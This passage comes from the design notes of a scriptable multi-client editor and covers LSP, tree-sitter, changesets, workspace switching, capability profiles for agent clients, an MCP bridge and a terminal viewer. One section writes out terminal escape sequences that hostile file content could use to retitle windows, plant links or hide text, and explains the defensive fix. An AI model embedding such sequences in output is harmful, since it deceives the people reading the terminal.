acknowledge dynamic registration and progress creation, and apply edits through
the atomic changeset path. Unknown methods receive JSON-RPC `-32601` rather
than a false success. The fake server makes hover conditional on receiving the
expected configuration, registration, and folder responses over the real
framed transport.

Authority splits along the plan's line: spawning a server runs a binary, so
`lsp-register-server`, `lsp-start`, and `lsp-stop` are Tier-A trusted — absent
from MCP schemas and denied to confined profiles, so an agent cannot launch an
arbitrary process. The read surface (`lsp-diagnostics`, `lsp-ready?`,
`lsp-encoding`) is read authority and reaches readonly agents and MCP, so
language intelligence is visible to agents even though control is not;
`lsp-open`/`lsp-sync` are edit authority.

The read requests — `lsp-definition`, `lsp-references`, and `lsp-hover` — are
built on the cursor's byte offset converted to an LSP position under the
negotiated encoding. Their responses arrive during job-output processing, with
no current client, so any presentation must name the client captured when the
request was made: `lsp-goto` jumps that client to a definition by opening the
file, seeding the cursor, and moving its view through `core-steer-client` —
which is why cross-client steering was migrated before this. `lsp-test.sh`
drives one persistent connection through the whole flow against `fake-lsp.py`:
handshake and utf-8 negotiation, a published diagnostic read back, hover text,
a two-entry reference list, and a definition that steers the live client to
line 0 character 2 (byte 2); it also proves a readonly client reads diagnostics
but is denied `lsp-stop`.

Diagnostics reach the viewer through the render model: `lsp-current-diagnostics`
finds the current buffer's diagnostics across every live server,
`render-view` carries them as a `diagnostics` array, and `kmacs-view.py` shows a
count in the status line with a colored row per diagnostic below — the same
policy-in-Scheme, paint-in-the-viewer split as proposals and the picker, and
`lsp-test.sh` asserts the published diagnostic reaches the model. References
also reach the existing picker: the request captures its client before the
asynchronous response, labeled locations are installed for that identity, and
choosing one reuses the same steering path as definition. Diagnostics stay
anchored before a
server refresh: their published version and synchronized text define the old
coordinate space, then the exact buffer change stream forward-maps each marker
with the same rules used by proposal overlays. Multi-root
`workspace/symbol` search is present: each root may own a server for the same
filetype, buffer-local requests route to the longest matching root, and symbol
search fans out across every instance before de-duplicating the merged
`(name path line character)` results into client-owned picker jumps.
`textDocument/documentSymbol` accepts both protocol result shapes. Recursive
symbols flatten into parent/child labels while retaining selection coordinates,
then use the same captured-client picker and jump path as workspace symbols.
The picker captures its source version/text; same-document choices map their
old protocol position through exact history before steering, while any
cross-file `SymbolInformation` uses the ordinary location jump.
Reference and workspace-symbol pickers use that shared action as well, so all
pending location menus have one stale-coordinate policy.
`lsp-definition-jump` is the direct, menu-free form: it captures the requesting
client and source snapshot, then routes the asynchronous result through the
same version-aware action.
Hover has a direct presentation surface too: `lsp-hover-message` posts its
asynchronous result through the ordinary viewer-visible message stream.
`lsp-diagnostic-picker` turns the current buffer's published diagnostics into
severity-labeled jump actions without inventing another menu implementation.
`lsp-inlay-hints` requests whole-document hints, normalizes string or label-part
arrays, and retains their source version/text. The same change-stream mapping
keeps hint anchors attached through later edits; `render-view` exports neutral
virtual text and the terminal paints it dimly without mutating model text. An
initial request subscribes that URI: later successful `lsp-sync` calls enqueue a
fresh hint request after `didChange` on the same ordered process pipe. Servers
may still answer requests out of order, so per-URI generations discard any
reply older than the most recently issued hint request.
`workspace/inlayHint/refresh` is also handled honestly: the client acknowledges
the request and refreshes every subscribed URI from stored synchronized
version/text state, requiring no ambient current-buffer context. The JSON null
response is queued first, so a server that serializes request handling cannot
deadlock waiting behind the client's follow-up hint requests.

The generic completion menu is now independent of LSP. Producers submit
`(label replacement)` candidates, a byte range, and a filter query. Scheme
stably ranks prefix matches before other substring matches and retains the
source buffer/version with the range. Applying a candidate is one ordinary
`completion`-authored transaction only if that context is still current; an
intervening edit closes the menu with a stale-result message. The render model
exports labels, query, and highlighted index, and the terminal viewer paints
them without owning filtering or insertion policy. Insert-mode Tab chooses,
while Ctrl-N/Ctrl-P navigate.

`lsp-format` requests whole-document formatting with standard editor options,
converts TextEdits against the exact captured source text, and applies them as
one `lsp-format` changeset at the captured version. A delayed response that
races with a local transaction rejects atomically and is contained by the
ordinary async callback boundary.
`lsp-range-format` applies the same policy to the primary selection: oriented
selection endpoints normalize to an LSP range, and returned edits commit as one
exact-version `lsp-range-format` changeset through the shared applicator.
`lsp-set-format-options` keeps `tabSize` and `insertSpaces` as validated,
late-bound per-filetype Scheme policy; both formatting request forms read the
same live options object.

`lsp-completion` is its first protocol producer. It captures the requesting
identity, buffer, version, cursor, prefix range, and text before sending
`textDocument/completion`; the asynchronous response accepts either an array or
`CompletionList` and normalizes `insertText`/`textEdit.newText` candidates into
the generic menu. Filtering and replacement remain editor policy. A hermetic
late-response test edits after the request, observes the returned menu, and
proves choosing it is rejected without touching the newer buffer.

Incremental synchronization consumes that same content-bearing history rather
than rediffing. From the last synchronized text/version, Scheme converts every
native byte edit against a running pre-edit snapshot into negotiated utf-8 or
utf-16 LSP ranges. It compensates for multiple edits whose native coordinates
share one transaction base, and falls back to a whole-text change when history
continuity is unavailable or the server requests full sync. The fake server
independently applies the ranged edits and verifies exact reconstruction.

### Structural syntax migration

Tree-sitter remains an in-process library service: unlike LSP it has no process
or event loop, and parse/query latency sits on interactive and render paths.
Phase 2 now links the repository's existing vendored tree-sitter v0.25.9 runtime
plus C and Scheme grammars. `ts-languages` and `ts-parse` are signed read
authority; parsers are cached per grammar, each call parses the requesting
buffer's immutable snapshot, and unknown grammars fail inside the normal Scheme
error boundary. `ts-query` compiles Scheme-provided query source and returns
plain `(capture node-type start-byte end-byte)` records, preserving
tree-sitter's half-open byte coordinates without introducing line/column policy
in native code. C and Scheme parse-root plus query/error tests establish the
first two checkpoints. Selections × syntax now completes the first interactive
form: `ts-select` turns every query capture into a multicursor selection;
`ts-node-at` returns the innermost named node; repeated `ts-expand` climbs named
parents; and `ts-children` splits selections into named child nodes. Native
services return only node/type/byte records, while Scheme owns how multicursor
state changes.
Trees are cached per buffer, grammar, and public version together with the exact
source snapshot they describe. Later requests replay content-bearing history as
`TSInputEdit`s—adjusting coordinates when several edits share one transaction
base—then reparse with the edited old tree for subtree reuse. `ts-status`
exposes cached version and full/incremental counters for verification. Multi-edit
transactions apply tree edits from the end of their shared original coordinate
space and rebuild the cached source only once, rather than copying the entire
buffer after every delta. Their original start/end points are collected in one
forward source pass instead of rescanning each prefix per delta; inserted-newline
end points come directly from each replacement. Tests prove the one-rebuild,
one-point-pass invariants and that incremental
queries match a fresh full parse of identical bytes.
After a successful incremental parse, the core also retains tree-sitter's own
syntactic changed ranges between the edited old tree and its replacement.
`ts-changed-ranges` exposes their half-open bytes and row/byte-column points with
the cached-from and current-to versions; several unapplied history versions
collapse into one accurately stamped transition. Full parses reset it to an
empty same-version transition. This supplies partial highlighting with parser
evidence rather than guessed text damage.
Highlight policy is live Scheme data: `ts-set-highlighting` registers a query
and `(capture face)` mappings, while `ts-highlight-enable` chooses a configured
grammar per named buffer. The native service caches the last compiled query per
grammar and executes it over the incrementally maintained tree. Scheme caches
the resulting neutral spans by buffer/version/grammar/configuration, so repeated
renders of unchanged state do not traverse the query again; edits and live
configuration changes invalidate that cache. `ts-status` exposes native query
execution counts to verify the boundary. `render-view`
exports neutral byte spans with faces/captures; the terminal viewer alone maps
faces to ANSI, composes them around proposal overlays, and lets selections take
visual precedence. Tests cover exact C spans, movement after an edit, and
terminal styling.
Grammar routing is likewise Scheme-owned and buffer-local. Filetypes map to
registered grammars; `set-buffer-filetype` selects the current buffer's route
and `open-file` infers that route from a case-insensitive extension registry
(`c`/`h` and `scm`/`ss` by default) and enables its highlighter.
`syntax-select`, `syntax-node-at`, `syntax-expand`,
and `syntax-children` infer that grammar, so interactive policy does not leak a
language argument into every command. Tests prove two named buffers retain
independent routes. Forks and proposal branches inherit their source route and
highlighter while keeping independent lazy native parse caches; branch edits
become incremental after the first parse, and accepting or rejecting the branch
cleans its routing state.
[`tree-sitter-plan.md`](tree-sitter-plan.md) scopes query ranges, structural
selections, incremental tree handles, and neutral highlight spans. The cache
forward-maps intact spans across edits and uses bounded queries to refresh
merged raw and syntactic damage, falling back to a full query on discontinuity.
Native status counters expose both query calls and returned-capture volume, so
tests verify that a one-token edit does not rebuild an entire highlight list.
The stock queries retain Phase 1's full C and Scheme capture classes, and the
interactive `syntax-select`, `syntax-expand`, and `syntax-children` command trio
infers grammar from buffer filetype.

### Atomic multi-buffer changesets

`apply-changeset` is the native prerequisite for LSP rename, code actions, and
agent refactors spanning files. Its entries are `(buffer-name base-version
edits)`. The core resolves every name, rejects duplicates and stale versions,
validates all byte ranges, and constructs every resulting immutable rope before
changing any live buffer. Only then does it publish each snapshot, version,
undo entry, authorship record, and one shared `changeset-N` history identity.
A rejected part therefore leaves every buffer byte- and version-identical.

Changesets also fixed event fan-out: the core retains a pending-notification bit
per changed buffer, so watchers on every affected buffer wake after one request
instead of only watchers of the final part. Journaled changesets require every
changed target to be journaled and a trusted `journal-ledger-enable` session
ledger. The core syncs a prepare record to each buffer WAL, syncs one ledger
commit as the linearization point, and only then publishes the prepared rope
snapshots. Recovery verifies the immutable ledger identity and group commit;
uncommitted/torn prepares remain inert, while missing or mismatched ledgers fail
closed. [`changeset-wal-plan.md`](changeset-wal-plan.md) records the format and
tested crash matrix.

LSP rename is the first changeset consumer. Scheme normalizes both
`WorkspaceEdit.documentChanges` and `WorkspaceEdit.changes`, opens each target,
converts its 0-based range under the negotiated position encoding, and uses the
server's synchronized/versioned base with `apply-changeset` author
`lsp-rename`. The hermetic server renames two files in one response and the test
asserts identical `changeset-N` history identities. A delayed second response
races a local edit in only one target; its stale part rejects the whole rename,
leaving the otherwise-valid file untouched while the async failure is
contained.

Code actions complete the WorkspaceEdit path. `lsp-code-actions` sends the
current selection range and raw stored diagnostics; `lsp-code-action-picker`
captures the requester and presents titles through the stock picker. Choosing
an embedded `edit` applies author `code-action` through the atomic changeset;
choosing a `command` sends `workspace/executeCommand`. A server-initiated
`workspace/applyEdit` request is normalized through the same boundary as author
`lsp-server` and answered with `{applied: true|false}`. The fake server verifies
both the direct-edit and command-push routes end to end.

### Cross-client steering

`core-steer-client` is the session's one cross-client control: given a target
identity and a buffer, it retargets that connection's native buffer slot,
adjusts viewer reference counts, and — if the target is watching — pushes it a
view event so it repaints. It is the only place one connection reaches into
another's native view; ordinary editing still touches only the requester's own
slot. Selection stays Scheme policy keyed by `(client, buffer)`, so the caller
seeds the destination cursor through `set-client-selection` and the steered
client restores it on repaint. Outside a running session (the batch host) the
primitive raises `no-session`, and steering a name that is not connected
returns `#f` rather than erroring.

`roster.scm` is the policy over it, completing the phase-1 jump/follow model.
`announce-location` publishes the requester's current buffer and cursor offset
as ordinary presence, so any agent — readonly included — can make itself
followable. `steer-to` reads a rostered name's announced location and moves a
client there; because it moves someone else's screen it is edit authority,
while `announce-location` is read authority. The raw `core-steer-client`
primitive is granted to no profile: the allowlist-complement sweep denies it to
readonly and editor, so cross-client control is reachable only through the
vetted `steer-to` policy. A byte offset is the phase-2 cursor coordinate, so no
new line/column system is introduced.

The session test parks one editor on a buffer, publishes that location, and
then steers a *different* watching client to follow it: the follower receives a
pushed event and its next render shows the announced buffer and seeded cursor.
Steering a disconnected name is asserted to be a soft `#f` miss.

### Workspace switcher policy

[`workspace-fabric-plan.md`](workspace-fabric-plan.md) records the accepted
direction for keeping one server per workspace while making worktree, project,
agent, buffer, register, note, and investigation navigation feel like one
continuous editor environment.

`workspace-switcher.scm` preserves the viewer-not-host boundary from §9.6.
`workspace-sessions` asks an installed discovery provider for `(session
info-or-#f)` entries, turns them into labeled picker actions, and
`workspace-switch` delegates the chosen session to an installed window
provider. The editor does not know whether that provider targets tmux, kitty,
WezTerm, or another host.

Both provider setters are trusted authority; editors can open the switcher and
activate its vetted actions, while readonly clients can inspect discovery
results. The default discovery provider scans beside the running Unix socket
and includes only same-owner socket nodes. `workspace-announce` atomically
writes a bounded mode-`0600` metadata file and syncs its directory. Metadata
reads reject symlinks, non-regular files, wrong owners, and oversized payloads.
Opportunistic reaping is deliberately conservative: only a missing socket
allows its same-owner regular advertisement to be removed; a stale socket is
left alone.

The first workspace-fabric metadata increment is implemented above that same
opaque native transport. `workspace-current-advertisement` derives structured
JSON metadata for workspace roots, repository/worktree and branch identity,
connected clients, explicitly `role=agent` roster entries, edit activity,
modified-buffer and pending-proposal counts, plus configured host and host
target. `workspace-announce-current` publishes it atomically. Discovery parses
structured advertisements but preserves old string entries, and switcher
labels summarize branch, agents, modifications, and proposals. Repository and
host policy remain Scheme-owned; the native registry still only validates and
moves bounded bytes.

The second fabric increment preserves local context per identity. A
`request-complete` hook records the current buffer, oriented selections, mode,
active investigation, and ibuffer grouping. When the same identity reconnects,
the ordinary client hook restores its buffer slot and Scheme-owned context.
This makes a host-level workspace change reversible without treating tmux as
editor state. Structured switcher advertisements also expand explicitly
role-tagged agents into child actions. Selecting the workspace invokes
`workspace-switch`; selecting an agent invokes `workspace-follow` through its
separate injected provider. Both capture the human's current context first,
so following an agent does not replace the location restored on return.

The first tmux adapter keeps that host boundary explicit. It resolves a stable
target from advertised `hostTarget`, then workspace identity, then the session
socket name, and invokes `tmux select-window` with a shell-quoted target. A
missing target delegates `(session metadata target)` to an injected trusted
creation provider; agent rows similarly delegate `(session agent metadata
target)` to a separate trusted follow provider. Registry metadata is never
interpreted as a command or launcher. Tests replace the command runner and
host providers, so this policy is verified without requiring tmux in CI.

The fifth fabric increment adds cross-server previews without sharing buffer
objects between servers. Structured advertisements carry each buffer's name,
backing path, and modified state; agent rows also show status, current buffer,
and attributed edit count. The workspace picker renders both as child rows.
Choosing a buffer captures local return context, resolves the requested name
against fresh discovery data, and passes only the advertised path to a separate
trusted activation provider. This preserves one-server ownership and prevents
callers from using host policy with fabricated remote paths.

The eighth fabric increment adds a cross-workspace attention dashboard without
creating shared job or buffer state. A trusted local status provider contributes
normalized build, test, and attention fields to the existing structured
advertisement. `workspace-dashboard-summaries` joins those fields with agents,
modified buffers, and proposals, ordering failed or explicitly actionable
workspaces first. `workspace-dashboard` renders one activation row per
workspace plus child rows for human-readable attention messages; every action
uses the ordinary context-preserving `workspace-switch` path. Legacy and
partial advertisements degrade to zero counts and `unknown` statuses.
The shipped compile plugin installs the first concrete status provider. Builds
publish `running`, `passing`, or `failed` and attach a failure summary with the
parsed location count. Its independent test job runs `test-command` (default
`make test`), streams into `*test*`, and publishes the same lifecycle plus a
test-failure attention item. Both refresh the workspace advertisement at start
and completion; the dashboard module itself stays independent of `make` or any
other command. In the compile leader, `t` runs tests, `T` reruns them, `v`
shows test output, and `K` stops the test job.

Tests inject deterministic providers to verify labels, picker-key selection,
and malformed entries, then exercise the default provider in a live session.
They prove metadata round-trips, readonly discovery, trusted-only publication,
dead-advertisement cleanup, and preservation when a socket node still exists.
They also round-trip a structured advertisement through a live registry and
verify the richer label and derived metadata. A reconnect regression proves
buffer, selections, and mode restoration, while provider tests distinguish a
plain workspace activation from an agent-follow activation.

### Global marks and typed registers

The session register bank has one address space with typed lanes. Existing
`register`/`set-register` calls read and write the `copy` lane, so editing and
cross-session register behavior stays compatible. A named address may also
hold a `mark` lane without either value overwriting the other.

Marks are global across every buffer in the workspace server and retain the
complete oriented selection set. Each record carries its buffer, backing path,
version, creation line, and author. Restoring a live-buffer mark replays exact
transaction deltas: insertions before it move it forward, endpoints inside
replaced text collapse to the replacement start, and selection direction is
preserved. A mark can switch to another open buffer; a file-backed target can
be reopened by path. Marks are currently live-workspace state and are not yet
persisted across server restarts.

Normal-mode keys are deliberately compact:

```text
Z           set or replace the default ^ mark
z           jump to the default ^ mark
"aZ         set or replace named mark a
"az         jump to named mark a
<space>Z    append an unnamed mark
<space>z    open the mark-only picker
<space>"    open the copy-register picker
```

The leading `"` is Kakoune's literal register prefix. The Vim-style `m` and
`'` mark aliases are intentionally not installed. The default and named
bindings preserve Kakoune's register grammar; the Space bindings only add the
interactive and unnamed workflows.

The copy picker is likewise additive: it exposes the existing copy lane and
does not introduce a second register model, active-register state, or implicit
history. Choosing an entry pastes it through the same transaction path as the
ordinary paste command.

The mark picker groups entries by buffer and labels named addresses alongside
unnamed `·` entries, source line, and selection count. `register-picker` opens
the unified view; its `all`, `mark`, and `copy` filters operate over the same
typed bank. Choosing a mark restores it, while choosing a copy entry pastes
that lane through the ordinary editing transaction path. Tests prove a copy
and mark coexist at address `a`, cross-buffer jumps, edit-forward mapping,
unnamed picker actions, and type filtering.

### Investigations, sidecar notes, and ibuffer

Buffer hierarchy remains extension policy. `investigation.scm` stores generic
typed nodes and relations in Scheme, while native buffers stay flat. A
`contains` graph is rendered as the `*investigation*` hierarchy; graph nodes
may identify a live buffer, backing path, and oriented selection set. Visiting
a node returns to that source context. Cycles are contained by the projection,
and the graph can represent shared relationships without imposing ownership or
close semantics on buffers.

An `annotates` relation connects a graph node to an ordinary mutable
`*note:<node>*` sidecar buffer. Notes attached to source locations, generated
results, or whole buffers therefore survive regeneration of the readonly view.
Sidecars now have explicit `workspace`, `repository`, or `global` scope and
persist as identity-checked JSON through the same owner-only atomic byte store
used by shared registers. `sidecar-note-configure` selects its durable
directory; trusted deployments may instead inject read/write providers.

The storage identity records the workspace or repository owner plus a source
anchor. Git-backed anchors use the absolute common Git directory and a path
relative to the current worktree root, so the same repository note recovers
from a sibling worktree. Non-repository anchors retain their absolute path or
buffer identity, and selection ranges distinguish location notes. A compact
stable hash is only the storage filename: the full identity is stored in the
payload and checked on load, so a collision cannot return another note.
Notes save at request completion and may be flushed explicitly with
`sidecar-note-save`.

Investigations use the same model. `investigation-export` produces versioned
JSON containing reachable nodes and typed relations; runtime list structures
are normalized into portable arrays. `investigation-import` assigns fresh node
IDs and remaps every internal relation, avoiding collisions with the live
graph. Source nodes carry the same common-Git/worktree-relative anchors as
notes, so import resolves them beneath the current worktree while retaining
selection ranges and generic metadata. `investigation-save` and
`investigation-load` add workspace, repository, or global persistence keyed by
the investigation label. Repository scope is rejected when no Git identity is
available instead of sharing an ambiguous empty namespace.

The initial interaction is:

```text
<space>i    open the active investigation
<space>n    open a sidecar note for the current buffer

investigation: j/k move, enter visits, n annotates, g refreshes, q returns
```

`sidecar-note-scoped` (or `sidecar-note-open` through the tool surface) opens
an explicit scope; `set-sidecar-note-scope` changes the requesting client's
default while preserving `<space>n` as the simple workspace-scoped path.

`ibuffer.scm` renders live buffer name, modified state, and backing path in
`*ibuffer*`. It consumes the existing buffer APIs rather than creating a
second registry. Grouping providers return one neutral tree shape shared by
derived and graph-backed views. The default projection is recomputed as
workspace → nearest Git repository, with workspace files outside a repository,
external paths, and internal/pathless buffers in explicit sections. These
derived nodes never enter the investigation graph.

The `custom` provider renders explicit `buffer-group` nodes and their
`contains` relations from the graph. A buffer may therefore belong to several
custom groups without acquiring multiple owners. `ibuffer-custom-group-create`
and `ibuffer-custom-group-add` are the initial extension API; providers can be
added with `register-ibuffer-group-provider`.

```text
<space>b    open ibuffer

ibuffer: j/k move, enter visits or collapses a group, n annotates,
         a adds to the active investigation, r refreshes, q returns

grouping: g w selects workspace/repository (default)
          g a selects the flat projection
          g c selects custom graph groups
```

The graph-building procedures are generic so later LSP reference,
call-hierarchy, diagnostic, diff, and review extensions can add nested nodes
without changing the editor core. Tests cover nested rendering, source
selection restoration, mutable note reuse, derived repository/external/internal
classification, custom graph groups, collapse behavior, and ibuffer composition.

### Cross-session shared registers

Ordinary registers remain session-local. `shared-register-configure` points a
trusted host at an existing or new owner-only directory; native code rejects
unsafe permissions and path-like names. `shared-register-set` serializes a
validated string list as JSON, writes a mode-`0600` temporary file, fsyncs it,
renames it atomically, and fsyncs the bank directory. Reads use `O_NOFOLLOW`,
accept only regular files, and cap payloads at 16 MiB. Scheme parses and
revalidates the string array before exposing it.

`shared-register-push` and `shared-register-pull` bridge that explicit bank to
ordinary session registers. Readonly clients may consume a configured value;
only editors may publish or pull into mutable local state, and only trusted code
may configure filesystem authority. Tests round-trip values through two
independent editor processes, exercise push/pull, reject `../` traversal, and
prove readonly write denial.

### Identity and authority

Passing a capability map as the final server argument makes authority a server
decision:

```text
# identity profile
human editor
agent readonly
* readonly
```

```sh
phase2/bin/kmacs-core --server phase2/kmacs.scm "" /tmp/kmacs.sock ./capabilities
phase2/kmacs-client.py --client agent /tmp/kmacs.sock '(core-buffer-text)'
```

Exact identity entries win over `*`; without a wildcard, unmapped identities
are rejected during `HELLO`. Without a map the local development server uses
the `trusted` profile for compatibility. Profiles are immutable after the
handshake and visible as `core-current-profile`.

`readonly` and `editor` are injected Scheme worlds. The confined expression
sees a small pure base plus the profile's explicit grants. Every other root
procedure or macro is shadowed by an allowlist-complement sweep, and reflection,
evaluation/loading, filesystem, environment, process, and exit primitives are
denied in depth. This closes the extension confused-deputy hole: adding a new
root-level extension procedure does not silently grant it to existing profiles.
The end-to-end test proves both direct edit denial and ambient `system` denial,
including that the denied filesystem side effect never occurs.

## Signed API projection

`define-signature` declares a callable once: documentation, return type,
Tier-A visibility, required authority (`read`, `edit`, or `trusted`), and typed
parameters. Registration installs a runtime contract wrapper around the live
procedure. `signature-documentation` renders the same declaration for humans;
`tool-schemas` emits MCP-shaped JSON; and `invoke-tool` resolves and calls the
captured implementation through the same contract.

Schemas are filtered for the current connection profile. A readonly client
does not even see edit-authority tools, and the generic invoker independently
checks authority so a guessed hidden tool name is still denied. Closure-taking
or host-lifecycle primitives can be marked Tier-A-only and never project. The
test parses the emitted JSON independently, checks required parameter types,
asserts direct-call contract failures, and proves a readonly client cannot use
`invoke-tool` as a confused deputy for `set-selections`.

The initial signed surface covers buffer reads, byte slices, presence,
selections, selection mutation, word selection, and lifecycle control. Growing
the surface is now declarative. The MCP adapter below maps `tools/list` to
`tool-schemas` and `tools/call` to `invoke-tool` over the existing framed
session without another API definition.

## MCP adapter

`kmacs-mcp.py` is the first external consumer of the signed Phase 2 API. It
speaks newline-delimited MCP JSON-RPC over stdio and keeps one identity-bound
connection to the editor session:

```sh
KMACS_SOCKET=/tmp/kmacs.sock KMACS_CLIENT=agent phase2/kmacs-mcp.py
```

`tools/list` returns the live connection-filtered `tool-schemas`; `tools/call`
orders named JSON arguments according to that schema, converts them to Scheme
data, and calls `invoke-tool`. The adapter contains no hand-maintained tool
list or editor-operation switch. Unknown, hidden, malformed, contract-failing,
and capability-denied calls become MCP tool errors.

`mcp-test.sh` drives two real bridges against one server. The readonly bridge
sees and invokes buffer reads but cannot see or call `set_selections`; the
editor bridge receives that schema and successfully invokes it. This closes
the Phase 2 version of Phase 1's “one API, two consumers” loop: the Scheme image
and MCP agents execute the same signed procedures under the same connection
authority.

## Terminal viewer

`kmacs-view.py` is the first interactive terminal client:

```sh
phase2/kmacs-view.py --client human /tmp/kmacs.sock
```

It enters raw terminal mode, translates input into calls to the Scheme
`handle-key`, and repaints from the signed `render-view` JSON model. Scheme owns
the buffer text, oriented selections, proposal overlays, mode, messages,
version, identity, and profile shown by that model, and — since faces moved
into the image — what each of them looks like; the viewer only turns an
attribute set into escape sequences. Selected byte ranges render with reverse
video, proposal replacements as dim cyan ghost text, conflicted ghosts as dim
red insertions, and a status line shows live session state. Ctrl-C detaches the viewer without
stopping the server.

Messages have explicit ownership too. Synchronous commands post to their
requesting identity; asynchronous callbacks that captured a requester use
`message-for` (notably hover), while job/disk failures with no single owner post
session notices visible to every client. Each identity has its own clear
cutoff, so acknowledging a shared notice in one viewer does not erase it from
another. The multi-client test covers private isolation; async job and disk
tests cover ownerless session delivery, and the LSP test covers captured-owner
delivery.

`--keys-json` provides a headless path through the identical key and rendering
stack. `viewer-test.sh` uses it to enter insert mode, type `Hi`, return to
normal mode, and validate the resulting selection/version. A second readonly
viewer then observes the same state, proving the display is a client of the
shared session rather than a private editor copy.

The viewer multiplexes terminal input and subscribed session events. It updates
after local input and immediately after another client advances the buffer
version. `--watch-once` is the deterministic headless form used to prove a
readonly viewer wakes and observes an external editor's commit. The viewer
compares successive rendered rows and emits cursor-addressed erase/repaint
sequences only for changed rows (plus status when its state changes); the first
frame alone clears the screen. Selection styling is clipped and reset per row,
so independently damaged rows never inherit stale terminal attributes. The
test exercises a middle-row edit and proves untouched content rows are absent
from the emitted damage. It also proves a readonly proposal produces a pushed
same-version frame, is present in the render model, and paints as ghost text
while the underlying model text remains byte-identical.

### The reply is bytes, and one client was reading it as text

The viewer died with a `UnicodeDecodeError` on ordinary files, and the set it
died on is not exotic: **Cyrillic, Hebrew, `→`, most emoji, and CJK characters
like `一`**. Opening a file with a Russian comment in it took the editor down.

The cause is what an `EVAL` reply actually *is*. It is s7's own written form of
the value, and s7 writes a string by escaping bytes `0x00`–`0x1f` and
`0x7f`–`0x9f` as `\xNN;`, writing byte `0x0a` as a real newline, and leaving
every other byte raw. That is neither valid UTF-8 nor a Python literal — so
`.decode()` failed on the raw high bytes, and `ast.literal_eval` read `\x9f;`
as codepoint U+009F followed by a semicolon. A character breaks it whenever its
UTF-8 encoding happens to carry a byte in `0x80`–`0x9f`, which is why `é`
(`c3 a9`) was fine and `Д` (`d0 94`) was not.

`ast.literal_eval` was the wrong tool from the start — it interprets *Python's*
escapes on a string written by *Scheme*. The reply is bytes, so the viewer now
reads it as bytes and unescapes s7's actual vocabulary before decoding once, at
the end. `kmacs-client.py` and `kmacs-mcp.py` had the same strict `.decode()`
and the same failure; a tool returning a buffer with an arrow in it took the
whole MCP bridge down.

A buffer holding bytes that are not UTF-8 at all — an image opened by mistake —
decodes with replacement rather than strictly. Byte offsets in the model then
no longer correspond exactly to that text, which is a real limit and the reason
it is stated here; the alternative is the viewer refusing to draw the file at
all.

Fixed alongside it, in the same reading: **the MCP bridge parsed each line
outside its handler**, so one malformed line killed it with a Python traceback
and every later request went unanswered. A truncated write from the agent host
is enough to produce one. JSON-RPC has an answer for exactly this — `-32700`
with a null id — and valid JSON that is not an object (`[]`, `null`, `3`) now
gets `-32600` instead of reaching `.get` and raising there.

### A file is data, not a command

The viewer painted the bytes it was handed straight at the terminal. So the
*content* could drive it: a file containing `\x1b]0;…\x07` rewrote the window
title, `\x1b]8;;` drew a clickable link to wherever it liked, `\x1b[2J` cleared
the screen, and a bare `\r` overprinted a line so what you read was not what was
there. It does not take a hostile file for that to matter — grep output, a
compile buffer, a tmux capture, an agent's proposal and a language server's
diagnostic all reach the terminal through the same channel.

Every control byte is now replaced by **one codepoint** from Unicode's Control
Pictures block (`␛`, `␇`, `␀`, `␡`). The single-cell part is not cosmetic: every
geometry function in the viewer counts one column per character, so a
two-character form like `^G` would have put the caret a column away from the
byte under it.

Newline and tab are left alone — newline is the row separator, and tab is the
one control byte that occurs in ordinary source, where glyphing every indent
would make a Makefile unreadable.

It is applied on both channels, because both carry untrusted text. Buffer text
is substituted at paint time rather than in the model, since the model's byte
offsets are what selections, folds and highlight spans are expressed in and a
substitution there would shift all of them. Every single-line label — buffer
name, mode, diagnostic, completion item, picker entry, prompt, which-key column
— goes through a form that also replaces newlines, because a newline smuggled
into a label breaks the row apart and shifts everything below it, which is the
same injection one layer up.

### How wide a character is

Every geometry function counted **one column per character**, and three kinds
of text make that wrong: a CJK ideograph occupies two cells, a combining mark
occupies none, and a tab occupies however many it takes to reach the next stop.
`visible_length`, `wrap_styled`, `clip_pad`, the split-window grid and the
cell-to-offset mapping a mouse click uses were all off by the difference — so
on a line holding any of them, the caret sat somewhere other than under the
byte it named and a click resolved to the wrong character.

There is now one rule in one place. `advance(column, character)` says which
column you are in after painting a character, and everything that measures goes
through it; anything disagreeing with it disagrees with everything else.
Neither clipping nor wrapping will split a wide character, because half of one
is a cell the terminal fills with whatever it likes.

**Tabs are expanded to spaces** rather than left for the terminal, and that is
not a stylistic choice: a tab stop is counted from the terminal's *absolute*
columns, while a window in a split starts at an arbitrary x. The same row
painted at x=0 and at x=20 would land its text in different places. Expanding
here makes a row mean the same thing wherever it is put.

The two directions — byte to cell, and cell back to byte — are now **one shared
walk** rather than two copies of the rules, which is what the bug really was.
Two subtleties live in it, and both were wrong before. A tab's width is
measured from the LINE rather than from the wrapped row, because expansion
happens before wrapping — and for the same reason the spaces it becomes *can*
be split by a wrap, while a wide character cannot. A property test asserts the
inverse holds exactly over ten thousand offsets of text mixing tabs, CJK,
emoji, Cyrillic and combining marks, in every layout mode.

The one place the mapping is not injective is a **zero-width mark**: it shares
its cell with the character it decorates, so two byte offsets have one cell and
the cell can only name one of them. It names the base character, which is where
a caret belongs.

### The viewport

The render model is a cursor-centred byte slice, not a screenful, because the
editor does not know how large a terminal is. Deciding what of that slice fits
is therefore the viewer's job, and until it did that job it simply painted
every line the slice contained — on a long file the terminal scrolled the
cursor off the top and the user was looking at the wrong part of the buffer.

A viewport holds a remembered top line per window and clips the body to what
fits. Three rules make it behave like an editor rather than a follow-spot:

- it **holds still** while the cursor moves inside it, since recentring on
  every keystroke makes the screen lurch;
- it scrolls only once the cursor comes within `SCROLL_MARGIN` rows of an
  edge, so moving down shows what is coming rather than pinning the cursor to
  the last row;
- a cursor that lands more than a screenful away did not walk there, it jumped
  — to a search hit, a definition, a mark — so that case **recentres** instead
  of scrolling just far enough to leave the cursor on the bottom row with no
  context after it.

The remembered position is the **absolute byte offset** of the top line rather
than a row index, because the slice the editor sends is cursor-centred and
therefore slides underneath the viewer; a row index would mean something
different on the next frame. Each window in a split scrolls independently, so
two views of one file can sit at different places in it.

What is painted below the buffer — the status line, diagnostics, an open
prompt, a picker — is built *first*, and the body is given the space that
remains. A file longer than the terminal must not push the prompt off the
bottom.

Long lines wrap, and that is on by default: a line wider than the terminal has
to go somewhere, and truncating it hides text that is really there.
`(set-option "wrap" #f)` truncates instead, which is the right choice for wide
tabular data. Either way **no row is ever wider than the screen**, which is not
cosmetic — the single-window path used to emit rows of any length, so the
terminal wrapped them itself and shifted every row below, and a row-addressed
damage repaint cannot survive that.

Wrapping changes what a row *is*, so the viewport decides scrolling in
**screen** rows rather than logical lines. Anchoring only to logical lines
would make the bottom of a line taller than the window unreachable, and could
leave the cursor off screen entirely. What is remembered is correspondingly a
